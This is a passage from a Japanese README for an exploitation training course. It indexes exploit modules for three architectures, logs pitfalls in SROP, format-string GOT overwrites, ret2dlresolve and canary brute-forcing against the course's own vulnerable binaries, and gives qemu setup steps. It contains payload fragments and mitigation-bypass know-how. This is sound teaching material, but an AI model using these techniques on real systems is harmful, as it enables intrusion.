    - README: 段階数（`Lv1〜LvN` / `N段階` / 合計）・はしご・第4章の節・5.27 の対応表・5.30 の節・3アーキ対応表・付録B・付録D.3 の表
    - テスト側の直書き: `tests/test_levels_wiring.py` の `range(1, N)`、`tests/test_armhf_table.py` の2か所、`tests/test_levels_armhf_wiring.py` の `ORDER`
    - 雛形生成と整合チェックには [`tools/add_stage.py`](./tools/add_stage.py) を使う（`--num 24 --slug ... --binary ...` で雛形と差し替え表を出力、`--check` で台帳・Makefile・.gitignore・verify・README を突合）
    - **取りこぼしは `make test` と `make lint` が捕まえる**（実測: 新規ファイルを `git add` しないとメタテストが `No rule to make target` で落ちる。README を直さないと `段階数の食い違い` が 10 件出る）。**単一アーキだけに足すと `tests/test_lessons.py` の `gaps()==0` で落ちる**ので、3アーキぶん足すか、そのテストを直すかの二択
- `sigframe_dump.c` … カーネルが積む `rt_sigframe` を保存する道具（Lv14 の調査用）。`make tools` で `tools/bin/sigframe_dump` ができる。
- `verify.sh` … `make verify` の実体。clean build から全段階を検証する。
- `x64qemu.py` … x86_64 の題材を qemu-user 越しに起動するヘルパー（`setarch -R`、ゲスト libc のベース取得）。
- `hello_srop.c` … x64 の SROP 用題材（`read(0, buf, 2048)`、NX 有効・No PIE・カナリア無し）。
- `levels_x64/lv14_srop.py` … x64 の SROP。自作の sigframe で全レジスタを復元して `exit(42)`（`cs`/`ss` とフレーム位置が要点）。
- `levels_x64/lv15_got_overwrite.py` … x64 の Lv15（レベル7）。部分 RELRO の `printf@got` を `system` に差し替える。`hello_fmt_lazy` は `hello_fmt.c` を `-Wl,-z,relro,-z,lazy` でビルドしただけの変種。
- `levels_x64/lv19_fmt_read.py` … x64 の Lv19（レベル8）。`%s` で GOT を読んで libc のベースを出し、libc 先頭の `\x7fELF` で自己検証する。
- `hello_pie.c` / `levels_x64/lv18_pie_partial.py` … x64 の Lv18（レベル13）。fork サーバで PIE の戻り先を下位 2 バイトだけ書き換える（保存 RIP は buf+72、入力は「長さ2バイト＋本体」）。
- `hello_fork.c` / `levels_x64/lv13_fork_canary.py` … x64 の Lv13（レベル12）。fork サーバで canary を1バイトずつ総当たり（buf→canary は 72 バイト）。
- `hello_dl.c` / `levels_x64/lv21_dlresolve.py` … x64 の Lv21（レベル11）。No PIE + Partial RELRO で ret2dlresolve。`-fcf-protection=none` で `.plt.sec` を消すのが前提。
- `hello_pivot.c` / `levels_x64/lv16_pivot.py` … x64 の Lv16（レベル10）。保存 rbp を .bss の stage に向け、`middle` の `leave; ret` で sp を移す（保存 RIP には届かない設定）。
- `hello_static.c` / `levels_x64/lv20_static_syscall.py` … x64 の Lv20（レベル9）。`-static -no-pie` で libc.so を無くし、`gadgets.S` の `pop rdi/rsi/rdx/rax` + `syscall` で `execve("/bin/sh", ["-c", …])` を直に組む。
- `sigframe_dump_x64.c` … x86_64 の `rt_sigframe` を保存する道具（レイアウトの実測用）。`make tools` で `tools/bin/sigframe_dump_x64`（aarch64 ホストでは `qemu-x86_64 -L /usr/x86_64-linux-gnu` で走らせる）。
- `verify_x64.sh` … x64 の段階を qemu 越しに回す検証（`make x64` のあとに実行）。
- `verify_armhf.sh` … armhf の段階を qemu-arm 越しに回す検証（`make armhf` のあとに実行。ネイティブ実行は不可）。

- `fmtpayload.py` … `%hn` ラダーの組み立て（`halves_of` / `ladder` / `build_payload` / `written_values`）。x64 Lv15 と aarch64 Lv12・Lv15 が使う。テストは `tests/test_fmtpayload.py`（`make test`）。
- `qemu_common.py` … 3アーキの qemu 起動・`/proc/<pid>/maps` ベース取得・`checksec` 照合・送信/回収 (`send_and_collect`) の共通モジュール。
- `aarch64qemu.py` … aarch64 の題材を起動するヘルパー。aarch64 ホストでは素で、それ以外では `qemu-aarch64 -L …` 越しに起動する（`HELLO_QEMU=1` で強制）。
- `armhfqemu.py` … armhf の題材を `qemu-arm -L /usr/arm-linux-gnueabihf` 越しに起動するヘルパー。**env を空にする**のが要点（ゲストのスタック位置が固定になり、buf のアドレスが毎回同じになる）。
- `exploit_armhf.py` … armhf の入口（`--level Lv5` / `--all` / `--list` / `--verbose`）。実行は必ず `qemu-arm -L /usr/arm-linux-gnueabihf` 越し。
- `levels_armhf/` … armhf の段階（**Lv1〜Lv23**、1段階 = 1モジュール `lvNN_*.py`。Lv14/Lv18/Lv21 は理由つき SKIP）。`common.py` にオフセット 260・`bx sp` ガジェットのアドレス・空白バイトを避けたシェルコード・`elf_facts()`（readelf から緩和策を読む。CI の checksec は ARM32 を読めない）・`fortify_source` 判定が入っている。
- `gadgets_armhf.S` … armhf の固定ガジェット（`bx sp` / `pop {r0,r1,r2,r7,pc}` / `svc #0; pop {r0,r7,pc}` / `pop {r1,r2,r7,pc}` / `mov r0,sp` をページ境界に切り下げる）。`-no-pie` でビルドするのでアドレスが固定になる。
- `entropy.py` … ASLR と canary のエントロピー測定（`--arch aarch64|x64|armhf`）。ベースの下位16ビットが何通りか（`armhf` は canary 分布）を出す。`entropy_aarch64.py` は互換の入口。
- `sigframe_dump_armhf.c` … armhf の `rt_sigreturn` が読むフレームのオフセットを実測する道具（`uc_mcontext`=uc+20、`arm_pc`=uc+92、`arm_cpsr`=uc+96）。armhf の SROP が qemu で成立しないことの根拠を取るのに使った。
- `cet_probe.c` … CET（SHSTK/IBT）が CPU・カーネル・実行ファイルのどこまで有効かを測る道具（段階にする前の前提確認）。`make tools` で `tools/bin/cet_probe`。
- `TASKS.md` … レビューで見つかった穴と次の作業（T1〜）。番号は `T<数字>` の形（`T.1` ではない）。終わったタスクの本文は `tasks/Txx.md` に分割保存し、`TASKS.md` には参照リンクだけを残す。
- `lessons.py` … **3アーキ共通の講義番号**（1〜23）と各アーキの段階 ID の対応。未実装は `None` で、`gaps()` が不足を返す。`make list` と ch.6 の対応表がこれを見る（`tests/test_lessons.py` が両方向で見張る）。
- `tools/add_stage.py` … 段階追加の雛形・チェックリスト生成と、`registry` / `Makefile` / `.gitignore` / `verify*.sh` / `README.md` 間の整合検査（`--check`）。
- `tools/make_exercise.py` … 任意のアーキ・段階モジュールから、ペイロード・ROP 構築箇所を `TODO(exercise)` に置換した穴埋め演習スケルトンを動的生成する（`--arch aarch64 --level Lv11`）。
- `tools/check_toolchain.py` … Ubuntu 26.04 基準スナップショット（gcc 15 / glibc 2.43 / qemu 10 / pwntools 4）と現在環境のツールチェーン版のドリフトを検知・報告する。
- `tools/pre-commit.sh` … バイナリ・core ダンプ混入防止（`test_no_binaries.py`）・`shellcheck`・`check_readme.py` をコミット前に走らせる Git フック（`ln -sf ../../tools/pre-commit.sh .git/hooks/pre-commit` で有効化）。
- `requirements.txt` … venv 利用時および CI の pip フォールバック用の Python 依存パッケージ定義。
- `tools/clone_check.sh` … 一時ディレクトリに clone し直して「読者の初回体験」を通す（`make clone-check`）。手元の作業ツリーでは出ない『git に入れ忘れた』事故を捕まえる。
- `tools/check_shell.sh` … shellcheck と POSIX sh 構文でシェルスクリプトを検査する（`make lint` の先頭）。**shellcheck が無ければ失敗する**（以前は「無いのでスキップ」と出して成功扱いだったので、入っていない環境では検査が丸ごと消えていた）。走ったときは `shellcheck: 0 件（版）` を出力に残す。
- `tools/list_stages.py` … 段階の一覧（`make list` = 講義番号で横に揃えた表 / `make list-by-arch` = アーキごとの縦一覧）。
- `tools/verify_all.sh` … 3アーキの検証を並列で回す（`make verify-all` / `make stress`）。
- `tools/check_readme.py` … この README の内部リンク切れを見る自己点検（`make lint`）。
- `tools/readme_facts.py` … README に書いた**ビルド依存の数値**（`.space`、ガジェットのアドレス、静的リンク版のサイズと `svc` の数、`stage` / `win` のオフセット）を、いまのバイナリ（`nm` / `objdump` / `stat`）と突き合わせる（`make facts`）。`verify.sh` はビルド直後にこれを回す。
- `tools/report_timings.py` … `verify*.sh` が書き出す `timings.tsv` を集計し、上位の遅い段階と timeout（120s）接近警告を出す（CI の Step Summary 出力にも対応）。

> ℹ️ **`expect` の 2 義（T450）**: 各アーキ `registry.py` 内の辞書キー `"expect"` は **`preflight` が照合する緩和策の期待値**（`{"relro": ..., "canary": ..., "nx": ..., "pie": ...}`）、一方で `levels_aarch64/expect.py` は単純比較段階（Lv1/4/7/8/9）用の**共通ランナーモジュール**。

**3アーキで同じ規則**（片方だけ直す事故を防ぐため）:

| | aarch64 | x64 | armhf |
| --- | --- | --- | --- |
| 入口 | `exploit_aarch64.py --level Lv12` | `exploit_x64.py --level Lv15` | `exploit_armhf.py --level Lv1` |
| 実装のパッケージ | `levels_aarch64/` | `levels_x64/` | `levels_armhf/` |
| モジュール名 | `lvNN_<slug>.py` | `lvNN_<slug>.py` | `lvNN_<slug>.py` |
| 台帳 | `registry.py` の `LEVELS`＋`ORDER`（キーは表示名） | 同じ（`LEVELS`＋`ORDER`） | 同じ（`LEVELS`＋`ORDER`） |
| 台帳の項目 | `mod` / `binary` / `aslr` / `expect` / `marker` / `desc` | 同じ（x64 も `aslr`・`expect` を使い、`exploit_x64.py` が起動前に `preflight()` で緩和策を照合する） | 同じ |
| 共通部品 | `common.py` を `from .common import *` | 同じ | 同じ |
| 段階の関数 | `run() -> bool` | 同じ | 同じ |
| 配線の門番 | `tests/test_levels_wiring.py` | `tests/test_levels_x64_wiring.py` | `tests/test_levels_armhf_wiring.py` |

`--level` は名前でも番号でもよい（`normalize()` が `12` / `"12"` / `"Lv12"` を揃える）。

ビルドは `Makefile` 参照（`make aarch64` で ARM64 用、`make x64` で `x64/` に x86_64 用、`make armhf` で armhf 用を一括ビルド）。`make clean` は3アーキの生成物と `x64/` を消す。

---

## 付録C. 失敗集（踏んだ罠と、その正体）

> 💡 **初心者向け案内**: ここは開発・移植時に踏んだ障害事例と設計根拠のトラブルシュート索引です。本編の演習を進めるだけであれば**初回は読み飛ばして構いません**（詰まった症状に当たったときだけ下の小見出しから逆引きしてください）。

通らなかった話も残しておく。同じ穴に落ちる人が減るはず。

#### C.1 SROP・シグナル復帰（`rt_sigreturn`）

- **SROP で 8 バイトずらした**。`ucontext` を 168 バイトと覚えていて sigcontext を 296 に置いた。実際は `&uc_mcontext - uc = 176` で、フレーム先頭から 304。ずれても pc の位置だけは合ってしまい、「`si_addr` が設定した pc と一致するのに `SEGV_ACCERR`」という妙な壊れ方をする。フレームをダンプするまで気づけなかった
- **SROP で `fpsimd_context` を落とした**。`__reserved` をゼロで埋めれば通ると考えたが、+592 に magic `0x46508001` のレコードが無いとカーネルは不正なフレームとして落とす
- **SROP のガジェットを libc から探すのはビルド依存**。`libc.search(b"\x58\xc3")`（`pop rax ; ret`）は手元の cross libc にはあったが、CI の Ubuntu 26.04 の libc には無くて `StopIteration` で即死した。題材は No PIE なので、`gadgets.S` の固定アドレス（`gadget_pop_rax` / `gadget_syscall`）に切り替えてリークも探索も不要にした
- **qemu-user は自分で組んだ `rt_sigframe` での `rt_sigreturn` で落ちる**。SROP を qemu 越しに検証しようとすると `accel/tcg/cpu-exec.c:515: assertion failed: (cpu == current_cpu)` で qemu 本体が abort する（10.2.1）。実フレーム（ハンドラからの通常 return）は通るので、qemu の合成フレーム復帰だけのバグ。qemu 越しの検証範囲を決めるときの実例になった
- **qemu-arm は `rt_sigreturn` を自分で処理してしまい、SROP が成立しない**。armhf の SROP を組もうとして、`rt_sigframe`（`siginfo_t` 128 バイト + `ucontext`）を実測どおりに積み（`uc_mcontext` は uc+20、`arm_pc` は uc+92、`arm_cpsr` は uc+96）、`r7=173` で `svc #0` を撃ったところ、`-strace` に **`rt_sigreturn((nil)) = -1 errno=513 (Successful exit from sigreturn)`** の後に SIGSEGV が出た。**正体**: qemu-user はゲストのフレームを読まず、ホスト側のシグナル復帰として扱う（aarch64 を qemu 越しに回すと Lv14 SROP が落ちるのと同じ構造）。**armhf に SROP の段階は作っていない**（作っても qemu では実演できない）。フレームのオフセットは `sigframe_dump_armhf.c` で測れる

#### C.2 リーク・文字境界・命令制約（`scanf` / `read` / `%s` / `%hn`）

- **`%s` で GOT を読んだら 0 バイトだった**。`printf` のアドレスは下位バイトが `0x00` なので、`%s` は NUL で即終了して何も出さない。「読み出しに失敗した」のではなく「読めたが空」。`putchar@got` に変えたら 6 バイト取れた
- **`%0c` は 0 文字ではなく 1 文字出る**。`%hn` を `%<差分>c` で積み上げる書き方で、差分が 0 のときに `%0c` を出すとカウンタが 1 文字ぶん進み、以降の書き込みが全部ずれる。x64 の Lv15 で GOT に書いた値が 2 だけ大きい `0x4445` になり、「アドレスは合っているのに飛んだ先で SIGSEGV/SIGILL」という形で出た。差分 0 のときは `%c` を付けず `%<idx>$hn` だけを出す
- **`recvline` はバイナリのリークに使えない**。漏れたアドレスに 0x0a が入ると行が切れ、残りがバッファに溜まって以降のパースが全部ずれる。stdout を無バッファにして PIPE で受け、届きが止まるまで読んで末尾の改行だけ落とす形に変えた
- **scanf 段階のガジェットの下位バイトが 0x0c になっていた**。`gadget_exec_cmd` が `0x110c` に動いて、書式文字列段階のペイロードが全部「空白バイト混入」で捨てられていた。`.space 4` で `.text` をずらして `0x1110` に逃がした
- **`scanf` は NUL を書ける**。書式文字列の後ろを `A` で埋めると、その A と置いたポインタのバイト列が `%s` の出力に混ざる。埋めを `\x00` にすると printf がそこで止まり、リークだけを取り出せる
- **`scanf("%s")` は NUL を書く**。切れるのは**空白バイト（`0x09`〜`0x0d` と `0x20`）だけ**で、`0x00` は普通のデータとして書かれる。armhf の戻り先 `0x00010514` が壊れたのを「NUL で切れたから」と誤診しかけたが、実際の原因は `0x0c`（フォームフィード = 空白）。**正体**: 「NUL で切れる」は `printf` 側の話で、`scanf` は切らない
- **`mov x0, #1` / `mov x8, #93` が `scanf` に食われる**。前者は `0xd2800020` で LSB が `0x20`、後者は `0xd2800ba8` で `0x0b`。`eor` + `add`、`add x8, x8, #29` で回避した
- **`mprotect` の長さ `0x2000` は `scanf("%s")` で切れる**。リトルエンディアンで `00 20 00 00` になり、**0x20 が空白バイト**。実測では SIGSEGV になり、`0x3000`（`00 30 00 00`）にしたら通った。**正体**: ペイロードの数値も「空白バイトを含まないか」を検査する必要がある（アドレスだけ見ていると踏む）
- **`read` ループは EOF で抜ける**。`hello_aarch64_read` の `vuln` は `while (read(...) > 0)` なので、`shutdown("send")` を送らないと戻ってこず、チェーンに到達しない
- **`read(1024)` と `read(512)` が続くと、まとめて届いた2通が1回目に飲まれる**。ret2dlresolve（Lv21）は「偽の構造体 → 戻り先」の2回に分けて送るが、1回目の read が両方を読むと崩れる。**正体**: 1回目の送信を**ちょうど 1024 バイト**に埋めれば、read(1024) は必ず1通目で満ちる（並列実行で落ちていたのが直った）。加えて3回までやり直す
- **Lv6 を一度「再現しない」と誤判定した**。送信長を1条件だけ見て結論していた。257 バイトで LSB を潰す条件を試すと 7 バイト漏れる
- **Lv5 を別プロセスで撃って 0/10**。リークと本番を分けると、カナリアも PIE も別の値になる。同一プロセスで撃ち直す必要がある
- **`libc.search()` はリベース済みの絶対アドレスを返す**。`libc.address` を設定したあとに `libc.address + next(libc.search(...))` とすると二重に足して 47 ビットを超え、`0x1ffff...` のような不正なアドレスになる。SROP の検証でこれを踏んで、まず「フレームが悪い」と誤診した

#### C.3 フレーム・アライメント・ABI・RELRO / GOT

- **配列の長さはオフセットではない**。`char buf[64]` の canary が +64 にあると思って総当たりを書いたら、x64 のビルドでは `sub rsp, 0x60` で `buf` が `rbp-0x50`、canary が `rbp-0x8` になり、あいだに 8 バイトの詰め物が入って **+72** だった。全バイトが「1回目で当たる」という妙な結果になったら、まず `objdump` でフレームを読む
- **SP を 8 だけ進めると `SIGBUS`**。`ldr x30, [sp], #8` のガジェットを挟んだら次の `ldp` で `BUS_ADRALN`。aarch64 は SP ベースのアクセスに 16 バイト境界を要求するので、ガジェットは 16 バイト単位で SP を動かす
- **SP は 16 バイト境界でないと `ldp` が落ちる**。ピボット先の `.bss` 配列が `0x...d8`（8 バイト境界）だったため `SIGBUS` / `BUS_ADRALN` になった。`__attribute__((aligned(16)))` で解決
- **`br sp` は書けない**。`br` は汎用レジスタしか取れず SP を渡せない。`mov x16, sp ; br x16` の2命令にした
- **`ret` は `br x30` で pop しない**。`svc #0 ; ret` のガジェットを ROP から呼ぶと、`svc` が x30 を保つので同じガジェットに戻って無限ループになる（strace で `mprotect` が 22 万回）。`svc #0 ; mov x16, sp ; br x16` のガジェットを足して解決した
- **戻り先を `main+0xC` と決め打ちしていた**。`setvbuf` を1行足しただけで main の形が変わって `bl vuln` の位置がずれ、全部の PIE 計算が壊れた。ページ番号はバイナリの main、ページ内オフセットはリークの下位12ビットから取る（`pie_from_ret`）と決め打ちが消える
- **PIE ベースは 64KB 境界だった**。Lv18 を「16 通り総当たり」として作ったが、この箱は 20/20 で下位 16 ビットが 0。2 バイトの部分書き換えは一発で決まる。仮説を測って直した
- **ret2dlresolve は `.plt.sec` があると成立しない**。Ubuntu の gcc は既定で `-fcf-protection` を渡すので、PLT0 が `endbr64` 込みの別物になり `push [got+8] ; jmp [got+16]` にならない。`-fcf-protection=none` を明示し、`objdump` で PLT0 を確認してから撃つ。あわせて pwntools の `ROP` は `Could not satisfy setRegisters({'rdi': ...})` で止まるので、題材に `pop rdi; ret` を供給する（`gadgets.S` をリンクする）
- **aarch64 の relocation index はバイト数**。`reloc_arg = 3*(&GOT[n]-&GOT[2])-24` を「エントリ番号」と思い込んで 24 で割った値を渡したら、`_dl_fixup` の `Assertion 'JUMP_SLOT' failed` で止まった。`&GOT[3]` を渡すと 0 になるのが確認の決め手
- **`_dl_fixup` の `DT_VERSYM` 参照がセグメントの隙間を踏む**。偽シンボルの index が大きいと `vernum + 2*index` が未マップ（`0x402ee4`）を指して `SEGV_MAPERR`。`mmap(MAP_FIXED)` でそのページを埋めると版なしで解決される
- **`bic r0, r0, #0xfff` はアセンブルできない**。gas が `Error: invalid constant (fff) after fixup` で止まる（ARM の即値は 8 ビット + ローテートなので `0xfff` は表現できない）。**正体**: `lsr r0, r0, #12 ; lsl r0, r0, #12` に置き換える（下位 12 ビットを落とす）
- **armhf の関数アドレスは奇数（Thumb ビット付き）**。`win` のシンボルが `0x1050d` になり、戻り先に置くと **SIGILL**。`armhf` の gcc は既定で Thumb を出すため。**正体**: その題材だけ `-marm` でビルドする（Lv14）、または ELF のシンボル値をそのまま使う
- **`hello_global` は 5000 バイトでも落ちない**。落ちるのは 20000 バイトで、しかも SIGSEGV ではなく **`malloc(): corrupted top size`（rc=-6）**。**正体**: 溢れた先が glibc のヒープ管理領域に届くと、ヒープ側の検査が先に落とす。README の「5000 で SIGSEGV」は誤りで、実測に直した

#### C.4 `checksec`・FORTIFY・ビルド差・ハードウェア機能

- **静的リンクの `checksec` は `canary: yes` と言う**。libc.a 側の関数が `__stack_chk_fail` を参照しているためで、`-fno-stack-protector` でビルドした `main` のフレームにはカナリアが無い。Lv20 を「カナリアがあるから無理」と読み違えかけた（`objdump` の prologue に `fs:0x28` が無いことで確定）
- **静的真バイナリの `checksec` は canary yes と言う**。libc.a の `__stack_chk_fail` 参照を拾うためで、`vuln` にはカナリアが付いていない。判定を鵜呑みにせず `objdump` で自分のフレームを見る
- **CI の `checksec` は ARM32 の ELF を読めない。** GitHub の ubuntu-26.04 ランナー（両アーキ）で `checksec --file=hello_armhf --output=json` が **exit 2** になった（手元の 2.6.0 は同じバイナリを読める）。ホストのネイティブ・アーキ以外を扱えない版があるため、armhf の `common.py` は readelf で自前に `relro/canary/nx/pie` を判定し、checksec が読めたときだけ突き合わせる（`elf_facts`）。readelf 版が checksec と同じ答えを出すことは pytest が見ている
- **FORTIFY はアーキで「先に発火する検査」が違う**。x64 / aarch64 では `%hn` が `*** %n in writable segments ***` になるが、**armhf では位置指定の検査が先に走って** `*** invalid %N$ use detected ***` になる。`%n` のメッセージを見るには非位置指定で撃つ（`%65c%n`）。**正体**: 位置指定と `%n` の検査は別物で、両方を含むペイロードではどちらが先か分からない
- **PAC / BTI はこの箱では扱えない**。`-mbranch-protection=pac-ret` は通り `paciasp` も入るが、CPU が未対応（`HWCAP 0x119fff`、PACA ビットなし、`HWCAP2 0x0`）なので命令は NOP になる。「署名が効いて落ちる」様子は見せられない
- **Intel CET（シャドースタック / IBT）も CI の x64 runner では実演できない**（実測、run 39458834296）。`cet_probe.c` で測ると、CPU は SHSTK を持っている（`cpuid` の CET_SS=1）のに、カーネルが公開していない（`AT_HWCAP2 = 0x2` で SHSTK ビットが無い）。`arch_prctl(ARCH_SHSTK_STATUS)` は成功するが `status=0` で、shadow stack は有効にならない。`-fcf-protection=full` を付けたバイナリには `GNU_PROPERTY` の `IBT, SHSTK` と `endbr64` 22 個が入るのに、実行時に守られない — 「バイナリ側の準備」と「実際に守られるか」は別物だという良い例。IBT は CPU 側も 0

#### C.5 CLI・fork・core・`rm -f` の運用罠

- **fork 版が `strcpy` では総当たりできない**。`strcpy` は終端 NUL を書くので、カナリアの `0x00` を狙って書けない。「長さ 2 バイト + 本体」のバイナリ入力に変えて解決した
- **1 クラッシュ 1.14 秒**。この箱の `core_pattern` は apport へのパイプで、落ちるたびに外部プロセスが起動する。900 回総当たりすると 16 分かかるので、サーバ側で `prctl(PR_SET_DUMPABLE, 0)` を入れた（0.002 秒になった）
- **検証を回すと core が溜まる。** 段階は SIGSEGV / abort が期待値なので、qemu がクラッシュのたびに cwd へ core を書く。`.gitignore` に `*.core` があるため git からは見えず、実測で **782 本 / 7.3GB** まで積み上がっていた（1本 11MB）。**正体**: 検証スクリプトの冒頭で `ulimit -c 0`、モジュール側でも `resource.setrlimit(RLIMIT_CORE, (0, 0))`（`make lv` の単発実行はスクリプトを通らないため）。掃除は `rm -f *.core` でよい（再生成できる）
- **pwntools は全大文字の引数を勝手に食べる。** `pwnlib.args` は `sys.argv` から「大文字と数字だけの識別子」を取り除く（`LOG_LEVEL=debug` のような設定を想定している）。段階名 `SROP` を `--level SROP` と渡すと、argparse に届く前に消えて `error: argument --level: expected one argument` になる。**`--level=SROP` も `--level=srop` も通りません**（実測: 前者は `未知の段階: SROP`、後者は `未知の段階: srop`。`normalize()` に `srop` の別名が無いため）。**SROP は x64 では `Lv14`** なので、`--level 14` か `--level=Lv14` を使ってください（数字は pwnlib に食べられません。実測 `--level 14` = `RESULT: Lv14 PASS`）
- **`log.error()` は例外を投げる**。pwntools の `log.error` は `PwnlibException` を raise するので、失敗経路に置くと「失敗」ではなくトレースバックで落ちる（並列実行の負荷で Lv6 がこれで落ちた）。**正体**: 失敗として扱いたいときは `log.failure()` を使う
- **`rm -f hello_armhf*` はソースも消す**。生成物だけ消すつもりの glob が `hello_armhf_*.c`（題材のソース、複数本ある）にも当たり、まとめて消えてしまった（`git checkout -- .` で復旧）。**正体**: 生成物を消すときは `.gitignore` にある名前を列挙するか `make clean` を使う

#### C.6 検証スクリプト・偽陽性対策（テスト設計）

- **Lv19 の判定が嘘だった**。`system` に渡すコマンド文字列を vuln 側が echo するので、`"PWNED_LIBC_AARCH64" in out` は system が走っていなくても真になる。`uid=` を見るように直した。一度「Lv10 通った」と報告したが、あれは根拠が甘かった
- **検証スクリプトが失敗しても 0 で終わっていた**。`verify_x64.sh` の末尾が `[ ... ] && echo ALL PASS || echo "FAIL あり"` で、`echo` が最後のコマンドになるため失敗時も exit 0。CI の job は緑、中の検証は `FAIL=2` という「嘘の緑」になった。`exit "$fail"` を足し、失敗した段階のログ末尾をその場で出すようにした
- **対照実験の「落ちる」を例外で表現しない**。Full RELRO に同じペイロードを撃つと書き込みで SIGSEGV するので `recvline` が `EOFError` を上げる。それを握っていなかったため、CI では「対照が失敗した」ではなく「スクリプトが落ちた」形で FAIL していた。`except (EOFError, BrokenPipeError)` で受けて「落ちた＝書けなかった」として数える
- **「マーカーが出た」で成功と判定すると、題材が入力を echo するせいで偽陽性になる。** ret2plt で libc を漏らす段階（旧 Lv10）を足したとき、攻撃が失敗していても `scanf`/`printf` が入力の `echo PWNED_...` をそのまま出力し、マーカーが現れて **PASS と誤判定**した（実測: でたらめな `system` アドレスでも PASS）。**正体**: 判定は「シェルが展開した形」（例: `PWNED_... OK`）のように**入力の echo と字面が変わる**ものにする。同種の穴を armhf Lv15 でも見つけて直した（`echo${IFS}MARKER${IFS}OK` を送り、`MARKER OK` で判定）。旧 Lv10 は出力の切り分けが最後まで取れなかったので**段階ごと撤回**し、講義10 は Lv3 が兼ねる形に戻した
- **verify が「終了コード」だけを見ていると、失敗を検出しない段階が PASS する。** aarch64 の `verify.sh` は exit 0 だけを信じていたので、`run()` が何も検証せず True を返す段階（当時 8 本）は、攻撃が失敗しても PASS になり得た。台帳の `marker` が出力に出たことも条件に加えて塞いだ（`e8167c4`）。x64 の `lv02_aslr` は成功判定が常に True だったので、出力のマーカーを見るように直した
- **x64 の Lv5 / Lv6 / Lv7 は、実は一度もシェルを取れていなかった。** pty の子側を `set_tty()` で raw にしていたため、`\x04`（VEOF）は EOF ではなく「1 バイトのデータ」として `read()` に渡り、題材のループが終わらず `main` が return しない＝ROP チェーンが発火しない。それでも PASS していたのは、(1) Lv5 / Lv6 は「送った `id; hostname; echo MARKER` を題材が echo する」ことでマーカーが満たされ、(2) Lv7 は `main()` が `None` を返し、`run()` の「None は成功」で畳まれていたため。**正体**: 判定を台帳の marker に締めると Lv5 / Lv6 が落ち、`^D` の扱いを疑って分かった。直し方は3つ — `^D` を EOF に使う段階は `ICANON` を残した pty（`set_tty_canonical`）にする、送るコマンドは `${IFS}` 区切りにして判定は展開後の `MARKER OK` にする、`main()` は bool を返し `run()` はそれをそのまま返す。直したら Lv5 / Lv6 / Lv7 は実際に `uid=` と展開後のマーカーを出すようになった
- **動的に組み立てた送信文字列は、マーカーを grep しても見つからない。** x64 Lv2 の `CMD` は `stage_marker(2)` で組み立てていたため、直書きのマーカーを探す監査（`test_marker_source.py`）をすり抜けて残っていた。中身は `echo${IFS}<marker>` で、判定は `marker in out`。題材は `scanf` で読んだ入力を `printf("%s")` で返すので、**戻り先アドレスに 0x00 が無ければ**シェルコード（＝ `CMD` の文字列）まで echo され、シェルが動いていなくても判定が満たされる（実測: `A*264 + p64(0x4141414141414141) + CMD` でマーカーが出る。実アドレスは 0x00 を含むので偶然セーフだっただけ）。**正体**: 監査は「文字列」ではなく「送信」に着目する。`tests/test_sent_marker.py` が送信呼び出しと `CMD*` 定数を AST で集め、マーカーに触れるものは `${IFS}` 区切り＋`OK` を要求する（旧 Lv2 の形に戻すと落ちる）
## 付録D. 実行環境をまたぐ（クロスビルド＋qemu）

この教材は同じソースを x86_64 と AArch64 の両方で動かすので、手元のアーキと違うバイナリを作って走らせる場面が出る。実測した手順を、向きごとに分けて置いておく。

### D.1 この箱（aarch64）で x86_64 を動かす

```console
$ # root が無い環境は §3 の代案を見てください
$ sudo apt install -y qemu-user qemu-user-binfmt \
      gcc-x86-64-linux-gnu libc6-dev-amd64-cross binutils-x86-64-linux-gnu gdb-multiarch

$ make x64                                       # x64/ にクロスビルドする（これが正）
$ file x64/hello                                 # ELF 64-bit LSB pie executable, x86-64
$ qemu-x86_64 -L /usr/x86_64-linux-gnu ./x64/hello   # ← -L が要る
$ x86_64-linux-gnu-gcc -static -o hello_x64 hello.c && ./hello_x64   # static なら binfmt で直接動く
```

**`-L` を忘れると動かない。** ホストに `/lib64/ld-linux-x86-64.so.2` が無いので、`qemu-x86_64 ./hello` は `Could not open '/lib64/ld-linux-x86-64.so.2'` で落ちる（`rc=255`）。cross の libc は `/usr/x86_64-linux-gnu/` にあるので `-L` で教える（ret2libc 用に `/usr/x86_64-linux-gnu/lib/libc.so.6` を ELF で読む）。

- **`qemu-user-binfmt` は必須ではない**: `./verify_x64.sh` のように `qemu-x86_64 -L /usr/x86_64-linux-gnu` を明示するなら導入不要（システム全体の再起動後も有効にする設定）。
- **`binfmt` の有無で見え方が変わる**: 登録済みだと `./x64/hello` 直接実行時に qemu が横取りして `-L` 不足で `rc=255`、未登録ならカーネルが `Exec format error`（`rc=126`）を返す。


**x64 の段階を qemu 越しに実際に通した結果（実測）。** 専用の `make x64` を足して、`x64/` にクロスビルドする（ホストの aarch64 バイナリを上書きしない）。`./verify_x64.sh` で Lv2〜Lv9・Lv11〜Lv22 が通り（21 段階中 20）、Lv1 だけは qemu の制約で SKIP になる。

```console
$ make x64
$ ./verify_x64.sh
SKIP Lv1: qemu-user はゲストのスタックを rw- でマップするため、-z execstack の段階は実演できない
PASS Lv2 / Lv3 / Lv4 / Lv5 / Lv6 / Lv7 / Lv8 / Lv9 / Lv11 / Lv12 / Lv13 / Lv14 / Lv15 / Lv16 / Lv17 / Lv18 / Lv19 / Lv20 / Lv21 / Lv22
SKIP Lv1
PASS=20 FAIL=0 SKIP=1
```

移植で分かったことを4つ。

**1. `aslr=False` の代わりは `setarch -R`。** pwntools の `aslr=False` はネイティブ専用なので qemu 越しでは効かない。`setarch -R qemu-x86_64 ...`（ADDR_NO_RANDOMIZE）にすると、ゲストの SP が3回とも同じ値で一致した（この環境で `0xfffff71edd50`。値は起動時の環境変数の長さで数十バイト動くので、自分の箱で測り直す）。付けないと毎回変わる。

**2. ゲストの libc ベースは `/proc/<pid>/maps` から取る。** クロスビルドしたバイナリでは `elf.libc` が `None` になる（ホストの ldd に頼るため）。qemu プロセスの maps にはゲストの libc（`/usr/x86_64-linux-gnu/lib/libc.so.6`）が載っているので、そこから先頭アドレスを読む。ホストのディストロ向けに較正した `LIBC_RET_OFF`（`0x2a601`）は cross の libc には合わないので、`libc.address` は maps の値で上書きしている。

